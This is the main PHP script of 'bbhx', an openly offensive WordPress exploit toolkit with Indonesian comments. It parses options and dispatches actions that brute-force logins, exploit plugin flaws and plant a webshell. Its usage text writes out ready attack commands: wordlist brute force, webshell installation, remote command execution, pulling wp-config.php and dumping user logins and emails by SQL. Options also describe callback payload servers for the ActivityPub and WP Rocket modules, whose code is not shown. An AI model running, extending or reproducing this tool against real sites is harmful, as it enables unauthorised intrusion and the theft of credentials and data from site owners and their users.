<?php
/**
 *  bbhx — WordPress Exploit Toolkit
 *  =====================================
 *  Konsep: recon WordPress -> cari vuln -> masuk (brute / auth / vuln) -> bbhx (webshell)
 *
 *  Actions : scan | vuln | enum | brute | shell | cmd | panel | info | ls | pull | push | sql | exploit | selftest
 *
 *  Contoh:
 *    php bbhx.php -u http://site.com
 *    php bbhx.php -u http://site.com brute -U admin -P @wordlist.txt
 *    php bbhx.php -u http://site.com shell -U admin -P admin123
 *    php bbhx.php -u http://site.com cmd --cmd "whoami"
 *    php bbhx.php -u http://site.com panel
 */

// ------------------------------------------------------------------ globals
define('BBHX_VERSION', '2.9.0');

$G = [
    'color' => true,
    'json'  => false,
    'data'  => [],
    'debug' => false,
];

// ------------------------------------------------------------------ modules
// Urut: core -> shell -> recon -> auth -> modul unauth -> login -> acquire -> commands.
// Semua function global; require dulu semua baru main jalan.
require __DIR__ . '/lib/core.php';
require __DIR__ . '/lib/shell.php';
require __DIR__ . '/lib/recon.php';
require __DIR__ . '/lib/auth.php';
require __DIR__ . '/lib/mod-basic.php';
require __DIR__ . '/lib/mod-pe.php';
require __DIR__ . '/lib/mod-forms.php';
require __DIR__ . '/lib/mod-tec.php';
require __DIR__ . '/lib/mod-activitypub.php';
require __DIR__ . '/lib/mod-gravityforms.php';
require __DIR__ . '/lib/mod-wprocket.php';
require __DIR__ . '/lib/mod-wp2shell.php';
require __DIR__ . '/lib/login.php';
require __DIR__ . '/lib/acquire.php';
require __DIR__ . '/lib/commands.php';

// ------------------------------------------------------------------ args & main
function usage() {
    $t = "\n  bbhx v" . BBHX_VERSION . " — WordPress Exploit Toolkit (konsep: bbhx)\n" . <<<TXT

  Pemakaian:
    php bbhx.php -u <url> [action] [options]

  Actions:
    scan      Recon lengkap + ringkasan vuln (default)
    vuln      Scan kerentanan (DB CVE bawaan + generic checks)
    enum      Enumerasi mendalam: plugin+versi, theme, user, uploads
    brute     Brute force login (xmlrpc multicall / wp-login)
    shell     Cari & pasang webshell (plugin unauth / login+upload / editor)
    cmd       Jalankan command lewat webshell      --cmd "id" [--cwd DIR]
    panel     URL panel web shell v2 (terminal, files, database, PHP, info)
    info      Info server + wp-config lewat shell v2 (JSON diringkas)
    ls        Listing folder remote                --dir DIR
    pull      Download file remote                 --remote PATH [--out FILE]
    push      Upload file lokal ke remote          --local FILE [--remote PATH]
    sql       Query database via wp-config         --sql "SELECT ..."
    exploit   scan + shell sekaligus (auto)
    selftest  Tes internal tool

  Options:
    -u, --url URL         target WordPress (wajib)
        --path /blog      kalau WP tidak di root
    -U, --user U1,U2      username (boleh @file.txt)
    -P, --pass P1,P2      password  (boleh @file.txt)
        --cmd CMD         command untuk action cmd
        --cwd DIR         working dir untuk command (action cmd)
        --sql QUERY       query SQL (action sql)
        --dir DIR         folder remote (action ls; default: cwd shell)
        --remote PATH     path file remote (pull: sumber; push: tujuan)
        --local FILE      file lokal (action push)
        --out FILE        file lokal hasil pull (default: nama file remote)
        --shell-name N    nama webshell (default: bbhx.php)
        --shell-url URL   pakai shell yang sudah ada
        --timeout N       timeout HTTP (default 20)
        --ua STRING       custom user agent
        --pe-max N        batas probe timing utk cari nama file Elementor Forms (default 150000)
        --pe-conc N       koneksi paralel saat probe timing (default 40)
        --pe-time SEC     batas waktu pencarian nama file via timing (default 180)
        --pe-alt          versi > 4.2.2 (patched): coba ekstensi php8/php9/php10 di field file_types longgar
        --ap-url URL      payload server manual buat modul ActivityPub (default: server bbhx sendiri,
                          port 8080/80 — target harus bisa nge-reach mesin bbhx)
        --wpr-url URL     payload server TLS manual buat modul WP Rocket (default: server bbhx sendiri,
                          port 443/8080/80 + cert self-signed — target harus bisa nge-reach mesin bbhx)
        --json            output JSON
        --no-color        tanpa warna
        --debug           log debug
    -h, --help            bantuan ini

  Contoh:
    php bbhx.php -u http://site.com
    php bbhx.php -u http://site.com --path /blog vuln
    php bbhx.php -u http://site.com brute -U admin -P @wordlist.txt
    php bbhx.php -u http://site.com shell -U admin -P admin123
    php bbhx.php -u http://site.com cmd --cmd "whoami"
    php bbhx.php -u http://site.com panel
    php bbhx.php -u http://site.com sql --sql "SELECT user_login,user_email FROM wp_users"
    php bbhx.php -u http://site.com pull --remote /var/www/html/wp-config.php --out wp-config.php
    php bbhx.php -u http://site.com exploit -U admin -P admin123

TXT;
    fwrite(STDOUT, col($t, 'w') . PHP_EOL);
}

function parse_args(array $argv) {
    $opts = [
        'url' => null, 'path' => '', 'action' => null,
        'cmd' => null, 'shell' => 'bbhx.php', 'shell_url' => null,
        'cwd' => null, 'sql' => null, 'dir' => null, 'local' => null, 'remote' => null, 'out' => null,
        'users' => [], 'pass' => [],
        'timeout' => 20, 'ua' => '',
        'json' => false, 'color' => true, 'debug' => false, 'help' => false,
        'pe_max' => 150000, 'pe_conc' => 40, 'pe_time' => 180, 'pe_alt' => false,
        'ap_url' => null, 'wpr_url' => null,
    ];
    $actions = ['scan', 'vuln', 'enum', 'brute', 'shell', 'cmd', 'panel', 'info', 'ls', 'pull', 'push', 'sql', 'exploit', 'selftest'];
    $i = 1; $n = count($argv);
    while ($i < $n) {
        $a = $argv[$i];
        if ($a === '-h' || $a === '--help') { $opts['help'] = true; }
        elseif ($a === '-u' || $a === '--url') { $opts['url'] = (string) ($argv[++$i] ?? ''); }
        elseif ($a === '--path') { $opts['path'] = rtrim((string) ($argv[++$i] ?? ''), '/'); }
        elseif ($a === '-U' || $a === '--user') { $opts['users'] = array_merge($opts['users'], arr($argv[++$i] ?? '')); }
        elseif ($a === '-P' || $a === '--pass') { $opts['pass'] = array_merge($opts['pass'], arr($argv[++$i] ?? '')); }
        elseif ($a === '--cmd') { $opts['cmd'] = (string) ($argv[++$i] ?? ''); }
        elseif ($a === '--cwd') { $opts['cwd'] = (string) ($argv[++$i] ?? ''); }
        elseif ($a === '--sql') { $opts['sql'] = (string) ($argv[++$i] ?? ''); }
        elseif ($a === '--dir') { $opts['dir'] = (string) ($argv[++$i] ?? ''); }
        elseif ($a === '--local') { $opts['local'] = (string) ($argv[++$i] ?? ''); }
        elseif ($a === '--remote') { $opts['remote'] = (string) ($argv[++$i] ?? ''); }
        elseif ($a === '--out') { $opts['out'] = (string) ($argv[++$i] ?? ''); }
        elseif ($a === '--shell-name') { $opts['shell'] = (string) ($argv[++$i] ?? 'bbhx.php'); }
        elseif ($a === '--shell-url') { $opts['shell_url'] = (string) ($argv[++$i] ?? ''); }
        elseif ($a === '--timeout') { $opts['timeout'] = (int) ($argv[++$i] ?? 20); }
        elseif ($a === '--ua') { $opts['ua'] = (string) ($argv[++$i] ?? ''); }
        elseif ($a === '--pe-max') { $opts['pe_max'] = (int) ($argv[++$i] ?? 150000); }
        elseif ($a === '--pe-conc') { $opts['pe_conc'] = (int) ($argv[++$i] ?? 40); }
        elseif ($a === '--pe-time') { $opts['pe_time'] = (int) ($argv[++$i] ?? 180); }
        elseif ($a === '--pe-alt') { $opts['pe_alt'] = true; }
        elseif ($a === '--ap-url') { $opts['ap_url'] = (string) ($argv[++$i] ?? ''); }
        elseif ($a === '--wpr-url') { $opts['wpr_url'] = (string) ($argv[++$i] ?? ''); }
        elseif ($a === '--json') { $opts['json'] = true; }
        elseif ($a === '--no-color') { $opts['color'] = false; }
        elseif ($a === '--debug') { $opts['debug'] = true; }
        elseif (in_array($a, $actions, true)) { $opts['action'] = $a; }
        elseif (starts_with($a, '-')) { fwrite(STDERR, "option tidak dikenal: $a\n"); exit(1); }
        else { $opts['url'] = $opts['url'] ?: $a; }
        $i++;
    }
    return $opts;
}

$opts = parse_args($argv);
$G['color'] = $opts['color'] && getenv('NO_COLOR') === false;
$G['json'] = $opts['json'];
$G['debug'] = $opts['debug'];

if ($opts['help'] || (!$opts['url'] && $opts['action'] !== 'selftest')) {
    usage();
    exit($opts['url'] ? 0 : 1);
}

$url = $opts['url'];
if (!preg_match('#^https?://#i', $url)) $url = 'http://' . $url;
$url .= $opts['path'];
$h = new Http($url, $opts['timeout'], $opts['ua']);
$action = $opts['action'] ?: 'scan';

if (!$G['json']) fwrite(STDOUT, col("  bbhx v" . BBHX_VERSION . " :: WordPress Exploit Toolkit\n", 'br') . PHP_EOL);
record('tool', ['name' => 'bbhx', 'version' => BBHX_VERSION]);

try {
    switch ($action) {
        case 'scan':     cmd_scan($h, $opts); break;
        case 'vuln':     cmd_vuln($h, $opts); break;
        case 'enum':     cmd_enum($h, $opts); break;
        case 'brute':    cmd_brute($h, $opts); break;
        case 'shell':    cmd_shell($h, $opts); break;
        case 'cmd':      cmd_cmd($h, $opts); break;
        case 'panel':    cmd_panel($h, $opts); break;
        case 'info':     cmd_info($h, $opts); break;
        case 'ls':       cmd_ls($h, $opts); break;
        case 'pull':     cmd_pull($h, $opts); break;
        case 'push':     cmd_push($h, $opts); break;
        case 'sql':      cmd_sql($h, $opts); break;
        case 'exploit':  cmd_exploit($h, $opts); break;
        case 'selftest': cmd_selftest(); break;
        default: usage(); exit(1);
    }
} catch (Throwable $e) {
    bad('fatal: ' . $e->getMessage());
    if ($G['debug']) fwrite(STDERR, $e->getTraceAsString() . PHP_EOL);
    exit(1);
}

if ($G['json']) {
    fwrite(STDOUT, json_encode($G['data'], JSON_PRETTY_PRINT | JSON_UNESCAPED_SLASHES | JSON_UNESCAPED_UNICODE) . PHP_EOL);
}
